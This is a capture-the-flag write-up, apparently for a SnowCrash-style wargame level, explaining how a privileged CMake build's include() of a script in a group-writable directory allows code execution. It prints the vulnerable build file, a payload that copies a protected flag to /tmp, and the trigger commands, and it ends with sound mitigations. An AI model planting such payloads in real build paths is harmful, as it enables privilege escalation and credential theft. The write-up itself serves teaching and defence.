# level03 — Arbitrary code execution through a CMake `include()`

## 1. Summary

| | |
|---|---|
| **Target** | `/opt/snowcrash/level03/CMakeLists.txt` |
| **Entry point** | `/var/lib/burbclave/staging/build.cmake` (group-writable) |
| **Class** | Untrusted-path inclusion — build-system code execution |
| **Executed as** | `uid=2003(flag03)` |
| **Credential recovered** | `b209ea91ad7a5c2a0b0f4e195ca4` (password for `level04`) |

## 2. The build script

The project's `CMakeLists.txt` performs compile-time configuration, then reads a
runtime configuration file and includes a script from a path derived from it:

```cmake
file(READ "/etc/burbclave/burbclave.conf" CONF_CONTENT)

string(REGEX MATCH "runtime_base=([^\n]+)" _ ${CONF_CONTENT})
set(RUNTIME_BASE ${CMAKE_MATCH_1})

string(REGEX MATCH "workspace=([^\n]+)" _ ${CONF_CONTENT})
set(WORKSPACE_NAME ${CMAKE_MATCH_1})

string(CONCAT RESOLVED_BUILD_PATH "${RUNTIME_BASE}" "/" "${WORKSPACE_NAME}")

include(${RESOLVED_BUILD_PATH}/build.cmake)
```

`include()` is not a passive read: CMake parses and **executes** the target file
as part of configuring the project. Any file that reaches that path is therefore
arbitrary CMake code running with the build's privileges.

## 3. Why the path is attacker-controlled

The `include()` target resolves under `/var/lib/burbclave/staging/`. Ownership
on the VM:

```
drwxrwxr-x  root burbclave  /var/lib/burbclave
drwxrwxr-x  root burbclave  /var/lib/burbclave/staging
```

Both directories are **group-writable**, and `level03` is a member of the
`burbclave` group:

```
uid=1004(level03) gid=1006(level03) groups=1006(level03),988(burbclave),1001(levelgroup)
```

`/etc/burbclave/burbclave.conf` is not readable by `level03` (permission
denied), which is why the resolution is observed indirectly: the writable
directory the include target occupies is enough.

## 4. The exploit

`resources/build.cmake` is the payload dropped into the staging directory. It
runs `id` (to prove the effective identity), writes that proof to `/tmp`, and
then copies the protected flag out:

```cmake
execute_process(COMMAND id OUTPUT_VARIABLE UID_OUTPUT)
file(WRITE /tmp/flag03_proof.txt "${UID_OUTPUT}")
execute_process(COMMAND sh -c "cat /home/flag03/.flag > /tmp/flag03.txt")
```

Deployment and trigger:

```bash
# drop the payload (level03 is in group burbclave)
cp build.cmake /var/lib/burbclave/staging/build.cmake

# trigger the build configuration
cmake /opt/snowcrash/level03/

# collect the results
cat /tmp/flag03_proof.txt   # uid=2003(flag03) ...
cat /tmp/flag03.txt         # flag
```

## 5. Proof of execution

The `id` captured from inside `execute_process()` proves the substitution of
identity:

```
uid=2003(flag03) gid=2003(flag03) groups=2003(flag03),1002(flaggroup)
```

and the flag was written to `/tmp/flag03.txt`:

```
b209ea91ad7a5c2a0b0f4e195ca4
```

Verification: accepted as the SSH password for `level04`.

## 6. Root cause and mitigation

- **Root cause:** a privileged build includes a script from a directory writable
  by unprivileged users. The build's trust boundary is broken at the moment of
  `include()`.
- **Mitigation:** never place include targets in writable directories; keep
  build trees owned by the building account and outside group-writable paths;
  treat configuration values that form filesystem paths as untrusted input and
  validate them; run builds in an isolated container or with a dedicated
  user whose group contains no unprivileged accounts.
